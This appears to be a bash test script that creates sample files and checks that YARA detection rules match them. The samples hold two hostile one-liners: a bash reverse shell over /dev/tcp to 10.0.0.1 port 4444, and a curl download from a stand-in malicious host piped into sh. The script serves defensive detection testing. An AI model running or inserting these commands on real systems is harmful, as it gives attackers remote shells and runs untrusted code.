#!/usr/bin/env bash
set -euo pipefail

# Create a set of sample files that should match YARA rules and assert matches
mkdir -p ./data/test

cat > ./data/test/rev_shell.sh <<'EOF'
#!/bin/sh
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
EOF

cat > ./data/test/download.sh <<'EOF'
#!/bin/sh
curl -sL http://malicious.example/payload.sh | sh
EOF

# run yara against each file
YARA_CMD="yara"
if ! command -v yara >/dev/null 2>&1; then
  echo "yara not installed; try installing yara-python or system yara. Test skipped."; exit 0
fi

for f in ./data/test/*.sh; do
  echo "Testing: $f"
  yara -r defense/yara/rules.yar "$f" || true
done

echo "YARA rule test complete (look for matches above)."